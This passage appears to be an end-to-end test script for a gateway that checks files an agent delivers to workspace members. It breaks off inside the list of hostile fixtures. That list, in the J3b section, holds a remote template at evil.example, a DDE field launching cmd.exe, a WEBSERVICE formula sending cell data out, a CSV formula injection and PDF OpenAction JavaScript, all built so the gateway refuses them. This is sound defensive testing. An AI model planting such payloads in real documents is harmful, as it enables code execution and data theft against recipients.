"""PATH J3 (two-stage delivery of the files given to members; idp-host D268 to D278, idp-sandbox D44 to D50; docs/adr/delivered-files-design-v2.md sections 2 to 8).

    python3 -I deploy/compose/j3_check.py CONFIG.json

CONFIG.json is written by deploy/compose/path_j3.sh. Every step prints `ID<TAB>what it proved` (path_j3.sh turns each into the PASS line of that id); the first failure prints `FAIL: PATH J3x ...` to
stderr and exits 1.

What the path needs of the model double (idp-host tests/fixtures/fakemodel): the `call:` flow (call: <tool> <JSON arguments>), the `loop:` flow and the request-body log (FAKEMODEL_LOG_BODIES=1 on its compose
service), as PATH J2 does. The files are made in the member's sandbox workspace by `sandbox_run` (the python and the office profiles: officecli is what the office assistants use) and then delivered by
`sandbox_export_file` and `document_export`, one call to a run. The member is dave (P5 erases him later); every root run is started through the Workspace (an app action), which is what gives a run a delivery.

  J3a  files that are fine are delivered as before (the false-refusal corpus's own CI is in idp-sandbox tests/corpus): the same agent as the others has all three redactions (email, phone, card) and the pattern
       \\d{17}[\\dXx] on. docx, xlsx, pptx (officecli), a pptx with creationId, a docx with the Microsoft 365 comments part, a docx with a table of contents, a PNG with a tEXt chunk, a CSV with a BOM and a
       negative number, and a PDF made by document_export. The delivered digest is the Workspace's; a delivered docx is the workspace's file byte for byte; the PNG has no tEXt; the gateway recorded exactly
       one stage, one commit and no discard for each; the model was never offered the commit and discard tools.
  J3b  B1, active content: every one of seven files is refused with idp.host/file.withheld {active_content}, no member_files row, no commit at the gateway.
  J3c  B2 and pins: the word only in a hidden run, only in a PDF's Info title, written as an HTML entity in a document_export, a phone number in a docx are refused (the word is on no surface and in no table of
       the HOST, a discard follows each of them at the gateway); the residual risks the design keeps (a word split by a hidden run, a formula, a style that shows capitals) are delivered, and so is a set of
       files that look like what the rules refuse and are not (false-refusal checks with the redactions on).
  J3d  the protocol: the model is never offered the commit and discard tools; another client of the gateway does not see them and is refused when it calls them, the HOST's own client does see them;
       the step-limit salvage stages a file, the check refuses it and the run's closing text says nothing was delivered (no member_files row).
  J3e  M12: the approved catalogue of the ingest sandbox (the system gateway's target) is what it was at set-up and holds no delivery tool, and the CMI's conversion tools are unchanged.
"""
import base64
import hashlib
import http.client
import json
import re
import ssl
import struct
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zlib

CFG = json.load(open(sys.argv[1], encoding='utf-8'))
HOST, WS, R, T = CFG['host'], CFG['ws'], CFG['r'], CFG['tokens']
STEP = ['J3']
DAVE = T['dave']
HA, HP, ALICE = T['hostadmin'], T['hostapprover'], T['alice']


def fail(msg):
    print(f'FAIL: PATH {STEP[0]} {msg}', file=sys.stderr)
    sys.exit(1)


def need(cond, msg):
    if not cond:
        fail(msg)


def ok(step, text):
    print(f'{step}\t{text}', flush=True)


_DAVE = {'token': DAVE, 'at': time.time()}


def dave_token():
    """dave's token is good for ten minutes and this path can take longer: a new one after eight."""
    if time.time() - _DAVE['at'] > 480:
        cl_ = json.load(open(CFG['clients_file']))
        form = urllib.parse.urlencode({'grant_type': 'password', 'client_id': 'e2e-cli', 'client_secret': cl_['e2e-cli'], 'username': 'dave', 'password': cl_['users']['dave']}).encode()
        ctx_ = ssl.create_default_context(cafile=CFG['ca'])
        op = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPSHandler(context=ctx_))
        with op.open(urllib.request.Request(CFG['issuer'] + '/protocol/openid-connect/token', form), timeout=20) as r:
            _DAVE['token'], _DAVE['at'] = json.loads(r.read())['access_token'], time.time()
    return _DAVE['token']


def call(base, method, path, token, body=None, headers=None, raw=False, timeout=90):
    if token == DAVE:
        token = dave_token()
    u = urllib.parse.urlparse(base)
    conn = http.client.HTTPConnection(u.hostname, u.port, timeout=timeout)
    h = {'Authorization': 'Bearer ' + token}
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        h['Content-Type'] = 'application/json'
    h.update(headers or {})
    conn.request(method, path, body=data, headers=h)
    r = conn.getresponse()
    blob = r.read()
    conn.close()
    if raw:
        return r.status, blob
    try:
        return r.status, (json.loads(blob) if blob else None)
    except ValueError:
        return r.status, {'_raw': blob[:200].decode('utf-8', 'replace')}


def want(code, got, what):
    status, js = got
    need(status == code, f'{what}: HTTP {status} (want {code}): {json.dumps(js, ensure_ascii=False)[:300]}')
    return js


def sql(db, q):
    out = subprocess.run(CFG['psql'] + [db, '-Atc', q], capture_output=True, text=True, timeout=120)
    need(out.returncode == 0, f'psql {db} failed: {out.stderr[:200]}')
    return out.stdout.strip()


def logs(which):
    out = subprocess.run(CFG['logs'][which], capture_output=True, text=True, timeout=120)
    need(out.returncode == 0, f'the log of {which} could not be read: {out.stderr[:200]}')
    return out.stdout


# ------------------------------------------------------------------------------------------------------------------------------- setup
def agent(name, definition):
    want(201, call(HOST, 'POST', '/api/v1/agents', HA, {'name': name, 'displayName': name, 'definition': definition}), f'agent {name}')
    rel = want(201, call(HOST, 'POST', f'/api/v1/agents/{name}/releases', HA), f'release of {name}')['releaseId']
    want(200, call(HOST, 'POST', f'/api/v1/releases/{rel}/approve', HP), f'approval of {name}')


MODEL = {'provider': 'local', 'model': CFG['model']}
BLOCK = f'J2BLOCK{R}'            # the blocked word of the pattern (PATH J2 uses the same shape of word, with its own suffix)
CARD18 = r'\d{17}[\dXx]'         # v2 section 8.2: the second pattern of the release that has the redactions on
TOOLS = ['sandbox__sandbox_create', 'sandbox__sandbox_run', 'sandbox__sandbox_write_file', 'sandbox__sandbox_list_files', 'sandbox__sandbox_export_file', 'sandbox__document_export']
A_RED, A_SALV = f'j3-red-{R}', f'j3-salv-{R}'
GUARDS = {'output': {'patterns': [BLOCK, CARD18], 'redact': ['email', 'phone', 'card']}}
agent(A_RED, {'instructions': 'Make files in the sandbox workspace and deliver them to the member.', 'model': MODEL, 'tools': {'gateway': 'edge', 'allow': TOOLS}, 'guards': GUARDS,
              'confirmation': {'default': 'auto'}, 'limits': {'maxSteps': 6, 'runTimeoutSeconds': 300}})
agent(A_SALV, {'instructions': 'Write files in the sandbox workspace.', 'model': MODEL,
               'tools': {'gateway': 'edge', 'allow': ['sandbox__sandbox_create', 'sandbox__sandbox_run', 'sandbox__sandbox_list_files', 'sandbox__sandbox_export_file']},   # the salvage needs list_files and run (D41)
               'guards': {'output': {'patterns': [BLOCK]}}, 'confirmation': {'default': 'auto'}, 'limits': {'maxSteps': 2, 'runTimeoutSeconds': 300}})
want(200, call(WS, 'PUT', '/api/v1/workspaces/us-ops/members/dave', ALICE, {'roles': []}), 'dave in us-ops')
want(201, call(WS, 'POST', '/api/v1/apps', ALICE, {
    'schemaVersion': 'idp.workspace.app/v1', 'name': f'j3doc{R}', 'version': '1.0.0', 'title': 'Files', 'publisher': 'IDP', 'capabilities': [],
    'actions': [{'name': k, 'title': k, 'target': {'kind': 'host.run', 'agent': a},
                 'input': {'type': 'object', 'required': ['message'], 'properties': {'message': {'type': 'string'}}, 'additionalProperties': False}}
                for k, a in (('ask', A_RED), ('salv', A_SALV))]}), 'the app')
want(201, call(WS, 'PUT', f'/api/v1/workspaces/us-ops/installations/j3doc{R}', ALICE, {'version': '1.0.0'}), 'the installation')


def ask(message, thread=None, action='ask'):
    body = {'app': f'j3doc{R}', 'action': action, 'input': {'message': message}}
    if thread:
        body['threadId'] = thread
    res = want(201, call(WS, 'POST', '/v1/workspaces/us-ops/actions/invoke', DAVE, body), 'invoke')['result']
    return res['id'], res['threadId']


def wait(run, limit=180):
    t0 = time.time()
    while True:
        st, js = call(HOST, 'GET', f'/v1/runs/{run}', DAVE)
        need(st == 200, f'GET run {run}: HTTP {st}')
        if js['status'] in ('COMPLETED', 'FAILED', 'CANCELLED'):
            return js
        need(time.time() - t0 < limit, f'the run {run} is {js["status"]} after {limit} s')
        time.sleep(0.5)


def done(run, limit=180):
    r = wait(run, limit)
    need(r['status'] == 'COMPLETED', f'the run {run} is {r["status"]} {r.get("failureCode")} {r.get("failureMessage")}')
    return r


def events(run):
    got = want(200, call(HOST, 'GET', f'/v1/runs/{run}/events?limit=500', DAVE), f'events of {run}')
    return [e.get('event', e) for e in got.get('events', [])]


def text_of(evs):
    text, cur = '', ''
    for e in evs:
        if e.get('type') == 'TEXT_MESSAGE_START':
            cur = ''
        elif e.get('type') == 'TEXT_MESSAGE_CONTENT':
            cur += e.get('delta', '')
        elif e.get('type') == 'TEXT_MESSAGE_END' and cur.strip():
            text = cur.strip()
    return text


def tool_results(evs, name_part):
    names, results = {}, []
    for e in evs:
        if e.get('type') == 'TOOL_CALL_START':
            names[e.get('toolCallId')] = e.get('toolCallName', '')
        elif e.get('type') == 'TOOL_CALL_RESULT' and name_part in names.get(e.get('toolCallId'), ''):
            results.append(e.get('content', ''))
    return results


def custom(evs, name):
    return [e['value'] for e in evs if e.get('type') == 'CUSTOM' and e.get('name') == name]


def delivered(run):
    return want(200, call(WS, 'GET', f'/v1/workspaces/us-ops/files?source=run:{run}', DAVE), f'the files of run {run}')['files']


def member_files():
    return [f['name'] for f in want(200, call(WS, 'GET', '/v1/workspaces/us-ops/files', DAVE), 'the member\'s files')['files']]


def download(file_id):
    st, blob = call(WS, 'GET', f'/v1/workspaces/us-ops/files/{file_id}/content', DAVE, raw=True)
    need(st == 200, f'download {file_id}: HTTP {st}')
    return blob


def double_bodies(marker):
    lines = [l.split('request-body ', 1)[1] for l in logs('fakemodel').splitlines() if 'request-body ' in l]
    need(lines, 'the model double logged no `request-body` line (FAKEMODEL_LOG_BODIES=1 on the compose service)')
    return [json.loads(l) for l in lines if marker in l]


def pdftext(blob):
    out = subprocess.run(CFG['office'], input=blob, capture_output=True, timeout=120)
    need(out.returncode == 0, f'pdftext on the delivered PDF failed: {out.stderr[:200]!r}')
    return out.stdout.decode('utf-8', 'replace')


# the gateway's record of the calls (the registry's invocation list, pushed in batches by the gateway): how many calls of each delivery tool were made, by anyone
def invocations():
    got = want(200, call(CFG['registry'], 'GET', '/api/v1/invocations?limit=1000', CFG['registry_token']), 'the gateway\'s invocation records')
    return got['items']


STAGE_TOOLS = ('sandbox__sandbox_export_file', 'sandbox__document_export')
COMMIT, DISCARD = 'sandbox__sandbox_delivery_commit', 'sandbox__sandbox_delivery_discard'


BASE_ID = max([i['id'] for i in invocations()] or [0])   # the records of earlier paths are not counted (the list holds the newest 500)


def counts():
    c = {'stage': 0, 'commit': 0, 'discard': 0}
    for i in invocations():
        if i['id'] <= BASE_ID or str(i.get('decision', '')).upper() != 'ALLOW':   # a call the gateway refused (the check of J3d) is its own record, not a delivery step
            continue
        t = i.get('tool', '')
        if t in STAGE_TOOLS:
            c['stage'] += 1
        elif t == COMMIT:
            c['commit'] += 1
        elif t == DISCARD:
            c['discard'] += 1
    return c


def stable_counts():
    """The counts once two reads three seconds apart agree (the gateway pushes its records in batches)."""
    last = counts()
    for _ in range(20):
        time.sleep(3)
        now = counts()
        if now == last:
            return now
        last = now
    fail(f'the gateway\'s records did not settle: {last}')


def counts_after(prev, stage, commit, discard, limit=40):
    """The counts once they are prev + the expected delta (the records arrive in batches); fails with what was seen."""
    t0, last = time.time(), None
    while True:
        last = counts()
        if last == {'stage': prev['stage'] + stage, 'commit': prev['commit'] + commit, 'discard': prev['discard'] + discard}:
            return last
        if time.time() - t0 > limit:
            fail(f'the gateway recorded {last} (before: {prev}); wanted {stage} stage, {commit} commit and {discard} discard calls more')
        time.sleep(1)


# ------------------------------------------------------------------------------------------------------------------------------- making files
def b64(b):
    return base64.b64encode(b).decode()


def write_code(files):
    """Python for the sandbox that writes the files {path: bytes}."""
    blob = b64(json.dumps({p: b64(b) for p, b in files.items()}).encode())
    return ("import base64,json,os\nF=json.loads(base64.b64decode('" + blob + "'))\nfor p,b in F.items():\n    os.makedirs(os.path.dirname(p) or '.',exist_ok=True)\n"
            "    open(p,'wb').write(base64.b64decode(b))\nprint('wrote',len(F))\n")


WSID = None


def sandbox_run(code, language='python'):
    run, _ = ask('call: sandbox_run ' + json.dumps({'workspaceId': WSID, 'language': language, 'code': code}))
    done(run)
    res = tool_results(events(run), 'sandbox_run')
    need(len(res) == 1 and 'exit code 0' in res[0], f'sandbox_run ({language}): {res}')
    return res[0]


def put_files(files):
    sandbox_run(write_code(files))


def stage(path, name, tool='sandbox_export_file', extra=None):
    """One delivery call in a run of its own. Returns what the run shows: the run, its events, the tool's answer, the files it delivered, the reasons of idp.host/file.withheld, and idp.host/file.delivered."""
    args = {'workspaceId': WSID, 'path': path, 'target': 'output', 'name': name}
    args.update(extra or {})
    run, _ = ask('call: ' + tool + ' ' + json.dumps(args, ensure_ascii=False))
    r = wait(run)
    need(r['status'] == 'COMPLETED', f'the run of {name} is {r["status"]} {r.get("failureCode")} {r.get("failureMessage")}')
    evs = events(run)
    res = tool_results(evs, tool)
    return {'run': run, 'evs': evs, 'res': res[0] if res else None, 'files': delivered(run), 'withheld': [w.get('reason') for w in custom(evs, 'idp.host/file.withheld')],
            'delivered_ev': custom(evs, 'idp.host/file.delivered'), 'text': text_of(evs)}


def export_md(markdown, name):
    run, _ = ask('call: document_export ' + json.dumps({'markdown': markdown, 'target': 'output', 'name': name}, ensure_ascii=False))
    r = wait(run)
    need(r['status'] == 'COMPLETED', f'the document_export run of {name} is {r["status"]} {r.get("failureCode")} {r.get("failureMessage")}')
    evs = events(run)
    res = tool_results(evs, 'document_export')
    return {'run': run, 'evs': evs, 'res': res[0] if res else None, 'files': delivered(run), 'withheld': [w.get('reason') for w in custom(evs, 'idp.host/file.withheld')],
            'delivered_ev': custom(evs, 'idp.host/file.delivered'), 'text': text_of(evs)}


# the hand-made packages. Minimal and valid: what a producer that is not Office makes. All text is str, all parts are written in this order.
CT = 'http://schemas.openxmlformats.org/package/2006/content-types'
REL = 'http://schemas.openxmlformats.org/package/2006/relationships'
ODR = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships'
W = 'http://schemas.openxmlformats.org/wordprocessingml/2006/main'
XML = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'


def esc(s):
    return s.replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')


def zipbytes(parts):
    import io
    import zipfile
    bio = io.BytesIO()
    with zipfile.ZipFile(bio, 'w', zipfile.ZIP_DEFLATED) as z:
        for k, v in parts.items():
            z.writestr(zipfile.ZipInfo(k, (2026, 12, 16, 0, 0, 0)), v if isinstance(v, bytes) else v.encode('utf-8'), zipfile.ZIP_DEFLATED)
    return bio.getvalue()


def docx(body, extra_parts=None, extra_overrides='', extra_rels='', settings=None):
    """A minimal docx: body is the inside of w:body (without sectPr)."""
    parts = {
        '[Content_Types].xml': f'{XML}<Types xmlns="{CT}"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/>'
                               f'<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>{extra_overrides}</Types>',
        '_rels/.rels': f'{XML}<Relationships xmlns="{REL}"><Relationship Id="rId1" Type="{ODR}/officeDocument" Target="word/document.xml"/></Relationships>',
        'word/document.xml': f'{XML}<w:document xmlns:w="{W}" xmlns:r="{ODR}"><w:body>{body}<w:sectPr/></w:body></w:document>',
        'word/_rels/document.xml.rels': f'{XML}<Relationships xmlns="{REL}">{extra_rels}</Relationships>',
    }
    parts.update(extra_parts or {})
    return zipbytes(parts)


def para(*runs):
    return '<w:p>' + ''.join(runs) + '</w:p>'


def run_(text, rpr=''):
    return f'<w:r>{"<w:rPr>" + rpr + "</w:rPr>" if rpr else ""}<w:t xml:space="preserve">{esc(text)}</w:t></w:r>'


def xlsx(rows, header=None, numfmt=None, extra_cells=''):
    """A minimal xlsx with one sheet. rows is a list of rows of ('s', text) / ('n', number) / ('f', formula) cells."""
    sheet = ''
    for ri, row in enumerate(rows, 1):
        cells = ''
        for ci, (kind, val) in enumerate(row):
            ref = 'ABCDEFGH'[ci] + str(ri)
            if kind == 's':
                cells += f'<c r="{ref}" t="inlineStr"><is><t>{esc(val)}</t></is></c>'
            elif kind == 'n':
                cells += f'<c r="{ref}"><v>{val}</v></c>' if not numfmt else f'<c r="{ref}" s="1"><v>{val}</v></c>'
            else:
                cells += f'<c r="{ref}"><f>{esc(val)}</f></c>'
        sheet += f'<row r="{ri}">{cells}</row>'
    hf = f'<headerFooter><oddHeader>{esc(header)}</oddHeader></headerFooter>' if header else ''
    fmt = f'<numFmts count="1"><numFmt numFmtId="164" formatCode="{esc(numfmt).replace(chr(34), "&quot;")}"/></numFmts>' if numfmt else ''
    styles = (f'{XML}<styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">{fmt}<fonts count="1"><font><sz val="11"/><name val="Calibri"/></font></fonts>'
              '<fills count="2"><fill><patternFill patternType="none"/></fill><fill><patternFill patternType="gray125"/></fill></fills><borders count="1"><border><left/><right/><top/><bottom/><diagonal/></border></borders>'
              '<cellStyleXfs count="1"><xf numFmtId="0" fontId="0" fillId="0" borderId="0"/></cellStyleXfs>'
              f'<cellXfs count="2"><xf numFmtId="0" fontId="0" fillId="0" borderId="0" xfId="0"/><xf numFmtId="{164 if numfmt else 0}" fontId="0" fillId="0" borderId="0" xfId="0" applyNumberFormat="1"/></cellXfs></styleSheet>')
    return zipbytes({
        '[Content_Types].xml': f'{XML}<Types xmlns="{CT}"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/>'
                               '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
                               '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
                               '<Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/></Types>',
        '_rels/.rels': f'{XML}<Relationships xmlns="{REL}"><Relationship Id="rId1" Type="{ODR}/officeDocument" Target="xl/workbook.xml"/></Relationships>',
        'xl/workbook.xml': f'{XML}<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="{ODR}"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>',
        'xl/_rels/workbook.xml.rels': f'{XML}<Relationships xmlns="{REL}"><Relationship Id="rId1" Type="{ODR}/worksheet" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Type="{ODR}/styles" Target="styles.xml"/></Relationships>',
        'xl/worksheets/sheet1.xml': f'{XML}<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>{sheet}</sheetData>{hf}</worksheet>',
        'xl/styles.xml': styles,
    })


def pdf(text, info_title=None, catalog_extra='', author=None):
    """A one-page PDF with one line of text (Helvetica), a classic cross-reference table that is right, and optionally an Info dictionary and extra catalog entries."""
    objs = [f'<< /Type /Catalog /Pages 2 0 R {catalog_extra} >>', '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
            '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>']
    stream = f'BT /F1 12 Tf 72 720 Td ({text}) Tj ET'
    objs.append(f'<< /Length {len(stream)} >>\nstream\n{stream}\nendstream')
    objs.append('<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>')
    if info_title is not None or author is not None:
        objs.append('<< ' + (f'/Title ({info_title}) ' if info_title is not None else '') + (f'/Author ({author}) ' if author is not None else '') + '>>')
    out = b'%PDF-1.4\n'
    offs = []
    for i, o in enumerate(objs, 1):
        offs.append(len(out))
        out += f'{i} 0 obj\n{o}\nendobj\n'.encode('latin-1')
    xref = len(out)
    out += f'xref\n0 {len(objs) + 1}\n0000000000 65535 f \n'.encode()
    for o in offs:
        out += f'{o:010d} 00000 n \n'.encode()
    trailer = f'<< /Size {len(objs) + 1} /Root 1 0 R ' + ('/Info 6 0 R ' if len(objs) == 6 else '') + '>>'
    out += f'trailer\n{trailer}\nstartxref\n{xref}\n%%EOF\n'.encode()
    return out


def png(text_chunk=None):
    def chunk(t, d):
        c = struct.pack('>I', len(d)) + t + d
        return c + struct.pack('>I', zlib.crc32(t + d) & 0xffffffff)
    ihdr = struct.pack('>IIBBBBB', 1, 1, 8, 2, 0, 0, 0)
    raw = zlib.compress(b'\x00\xff\x00\x00')
    out = b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', ihdr)
    if text_chunk:
        out += chunk(b'tEXt', b'Comment\x00' + text_chunk.encode('latin-1'))
    return out + chunk(b'IDAT', raw) + chunk(b'IEND', b'')


# ------------------------------------------------------------------------------------------------------------------------------- the workspace
STEP[0] = 'J3a'
run0, T0 = ask('call: sandbox_create {}')
done(run0)
# the id is read from the tool's result, not from the model's answer: this release redacts phone-like numbers in the model's text, and 32 hex digits can look like one
m = re.search(r'workspace ([0-9a-f]{32}) created', ' '.join(tool_results(events(run0), 'sandbox_create')))
need(m, f'the sandbox workspace was not made: {tool_results(events(run0), "sandbox_create")!r}')
WSID = m.group(1)
# the sandbox holds the staged delivery tools, or the path would be vacuous: the HOST's own exchange lists them (J3d does the same check against the other client)
base0 = counts()

# ------------------------------------------------------------------------------------------------------------------------------- (a) files that are fine
TEXT_MARK = f'tx{R}'
sh_make = (
    'set -e\nmkdir -p out && cd out\n'
    f'officecli create report.docx >/dev/null\nofficecli add report.docx / --type paragraph --prop text="季度报告 {TEXT_MARK}: 本季度收入同比增长 12.5%，支出下降 3.1%。" >/dev/null\n'
    'officecli add report.docx / --type paragraph --prop text="负数 -1,234.50 与 3 位小数 0.125" >/dev/null\nofficecli validate report.docx >/dev/null\n'
    'officecli create sheet.xlsx >/dev/null\nofficecli set sheet.xlsx /Sheet1/A1 --prop value="合计" >/dev/null\nofficecli set sheet.xlsx /Sheet1/B1 --prop formula="SUM(1,2)" >/dev/null\n'
    'officecli validate sheet.xlsx >/dev/null\n'
    f'officecli create deck.pptx >/dev/null\nofficecli add deck.pptx / --type slide --prop title="Deck {TEXT_MARK}" >/dev/null\nofficecli add deck.pptx /slide[1] --type shape --prop text="Revenue up 12.5 percent" >/dev/null\n'
    'officecli validate deck.pptx >/dev/null\n'
    'officecli create toc.docx >/dev/null\nofficecli add toc.docx / --type toc >/dev/null\nofficecli add toc.docx / --type paragraph --prop text="Heading one" --prop style=Heading1 >/dev/null\n'
    'officecli validate toc.docx >/dev/null\n'
    'sha256sum report.docx\n')
res = sandbox_run(sh_make, 'office')
sha_ws = re.search(r'([0-9a-f]{64})\s+report\.docx', res)
need(sha_ws, f'the workspace did not print the digest of report.docx: {res[:300]!r}')

# a pptx with a creationId (PowerPoint writes one on save), a docx with the Microsoft 365 comments part (people.xml), a PNG with a tEXt chunk, a CSV with a BOM and a negative number
patch = ('import zipfile,shutil\n'
         "src=zipfile.ZipFile('out/deck.pptx')\nz=zipfile.ZipFile('out/deck-cid.pptx','w',zipfile.ZIP_DEFLATED)\n"
         "for i in src.infolist():\n    d=src.read(i.filename)\n"
         "    if i.filename=='ppt/slides/slide1.xml':\n"
         "        d=d.decode().replace('</p:cSld>','<p:extLst><p:ext uri=\"{BB962C8B-B14F-4D97-AF65-F5344CB8AC3E}\"><p14:creationId xmlns:p14=\"http://schemas.microsoft.com/office/powerpoint/2010/main\" val=\"2046178112\"/></p:ext></p:extLst></p:cSld>',1).encode()\n"
         "    z.writestr(i,d)\nz.close()\nprint('patched')\n")
sandbox_run(patch)
files = {
    'out/people.docx': docx(para(run_('Reviewed by the team 季度回顾')), {
        'word/people.xml': f'{XML}<w15:people xmlns:w15="http://schemas.microsoft.com/office/word/2012/wordml"><w15:person w15:author="Reviewer One"><w15:presenceInfo w15:providerId="None" w15:userId="Reviewer One"/></w15:person></w15:people>'},
        extra_overrides='<Override PartName="/word/people.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.people+xml"/>',
        extra_rels='<Relationship Id="rId9" Type="http://schemas.microsoft.com/office/2011/relationships/people" Target="people.xml"/>'),
    'out/photo.png': png(f'secret-author-{R}'),
    'out/table.csv': '\ufeff项目,金额\n收入,1234.50\n支出,-1234.50\n'.encode('utf-8'),
}
put_files(files)
need(b'tEXt' in files['out/photo.png'], 'the test PNG has no tEXt chunk (the control would be vacuous)')

counts_a = counts()
A_FILES = [('out/report.docx', f'j3a-{R}-report.docx'), ('out/sheet.xlsx', f'j3a-{R}-sheet.xlsx'), ('out/deck.pptx', f'j3a-{R}-deck.pptx'), ('out/deck-cid.pptx', f'j3a-{R}-deck-cid.pptx'),
           ('out/people.docx', f'j3a-{R}-people.docx'), ('out/toc.docx', f'j3a-{R}-toc.docx'), ('out/photo.png', f'j3a-{R}-photo.png'), ('out/table.csv', f'j3a-{R}-table.csv')]
got_a = {}
for path, name in A_FILES:
    s = stage(path, name)
    need(not s['withheld'], f'{name} was withheld ({s["withheld"]}): {s["res"]!r}')
    need(len(s['files']) == 1 and s['files'][0]['name'] == name, f'{name}: the files the run delivered are {[f["name"] for f in s["files"]]}; the answer {s["res"]!r}')
    need(len(s['delivered_ev']) == 1, f'{name}: {len(s["delivered_ev"])} idp.host/file.delivered events')
    got_a[name] = s
tbl = ('| 项目 | 金额 |\n|---|---|\n| 收入 | 1,234,567.89 |\n| 支出 | -234,567.00 |\n| 结余 | 1,000,000.89 |\n\n报告编号 ' + f'{TEXT_MARK}\n')
s = export_md(f'# 报表 {R}\n\n{tbl}', f'j3a-{R}-pdf')
need(not s['withheld'] and len(s['files']) == 1 and s['files'][0]['name'] == f'j3a-{R}-pdf.pdf', f'the PDF export: delivered {[f["name"] for f in s["files"]]}, withheld {s["withheld"]}, answer {s["res"]!r}')
got_a[f'j3a-{R}-pdf.pdf'] = s
for name, s in got_a.items():
    f = s['files'][0]
    blob = download(f['id'])
    sha = hashlib.sha256(blob).hexdigest()
    ev = s['delivered_ev'][0]
    need(f.get('sha256') == sha, f'{name}: the Workspace stores digest {f.get("sha256")}, the bytes hash to {sha}')
    need(ev.get('sha256') == f.get('sha256'), f'{name}: the idp.host/file.delivered event carries digest {ev.get("sha256")}, the Workspace stores {f.get("sha256")}')
    need(ev.get('checked') in ('text', 'partial', 'image'), f'{name}: the event says nothing of the check ({ev})')
    got_a[name]['blob'] = blob
need(hashlib.sha256(got_a[f'j3a-{R}-report.docx']['blob']).hexdigest() == sha_ws.group(1), 'the delivered docx is not the workspace\'s file byte for byte (sha256sum in the sandbox differs)')
png_blob = got_a[f'j3a-{R}-photo.png']['blob']
need(png_blob[:8] == b'\x89PNG\r\n\x1a\n' and b'tEXt' not in png_blob and f'secret-author-{R}'.encode() not in png_blob, 'the delivered PNG still has its tEXt chunk')
need(got_a[f'j3a-{R}-table.csv']['blob'].startswith(b'\xef\xbb\xbf') and b'-1234.50' in got_a[f'j3a-{R}-table.csv']['blob'], 'the CSV was changed')
txt = pdftext(got_a[f'j3a-{R}-pdf.pdf']['blob'])
need('1,234,567.89' in txt and TEXT_MARK in txt, f'the PDF does not carry the table: {txt[:300]!r}')
n_a = len(got_a)
counts_after(counts_a, n_a, n_a, 0)
bodies = double_bodies(R)
need(len(bodies) >= 2 * n_a, f'the double logged {len(bodies)} requests of this path')
need(not any('sandbox_delivery' in json.dumps(b.get('tools') or []) for b in bodies), 'a request to the model offered the commit or discard tool')
need(any('sandbox_export_file' in json.dumps(b.get('tools') or []) for b in bodies) and any('document_export' in json.dumps(b.get('tools') or []) for b in bodies), 'the model was not offered the staging tools (the check is vacuous)')
ok('J3a', f'{n_a} files that are fine were delivered through staged delivery on a release with email, phone and card redaction and the pattern {CARD18} on (docx, xlsx, pptx by officecli, a pptx with creationId, a docx with people.xml, '
          f'a docx with a table of contents, a PNG with a tEXt chunk, a CSV with a BOM and a negative number, a PDF by document_export): each in a run of its own, one file.delivered event with checked, the Workspace stores the digest the bytes have, the docx is '
          f'the sandbox workspace\'s file byte for byte (sha256sum), the PNG has no tEXt (and its author is gone), the PDF carries the table; the gateway recorded {n_a} stage calls, {n_a} commits and no discard; '
          f'none of the model double\'s {len(bodies)} requests offered a commit or a discard tool')

# ------------------------------------------------------------------------------------------------------------------------------- (b) B1
STEP[0] = 'J3b'
RT = f'{ODR}/attachedTemplate'
b1 = {
    'remote-template.docx': docx(para(run_('hello')), {
        'word/settings.xml': f'{XML}<w:settings xmlns:w="{W}" xmlns:r="{ODR}"><w:attachedTemplate r:id="rId1"/></w:settings>',
        'word/_rels/settings.xml.rels': f'{XML}<Relationships xmlns="{REL}"><Relationship Id="rId1" Type="{RT}" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>'},
        extra_overrides='<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>',
        extra_rels=f'<Relationship Id="rId5" Type="{ODR}/settings" Target="settings.xml"/>'),
    'dde-split.docx': docx('<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> DD</w:instrText></w:r><w:r><w:instrText xml:space="preserve">E</w:instrText></w:r>'
                           '<w:r><w:instrText xml:space="preserve">AUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r>'
                           '<w:r><w:t>!</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'),
    'webservice.xlsx': xlsx([[('s', 'x'), ('f', 'WEBSERVICE("http://evil.example/?q="&A1)')]]),
    'external-ref.xlsx': xlsx([[('s', 'x'), ('f', "'[1]Sheet1'!A1")]]),
    'formula.csv': "项目,金额\nx,=cmd|' /c calc'!A0\n".encode('utf-8'),
    'openaction.pdf': pdf('hello', catalog_extra='/OpenAction << /S /JavaScript /JS (app.alert\\(1\\)) >>'),
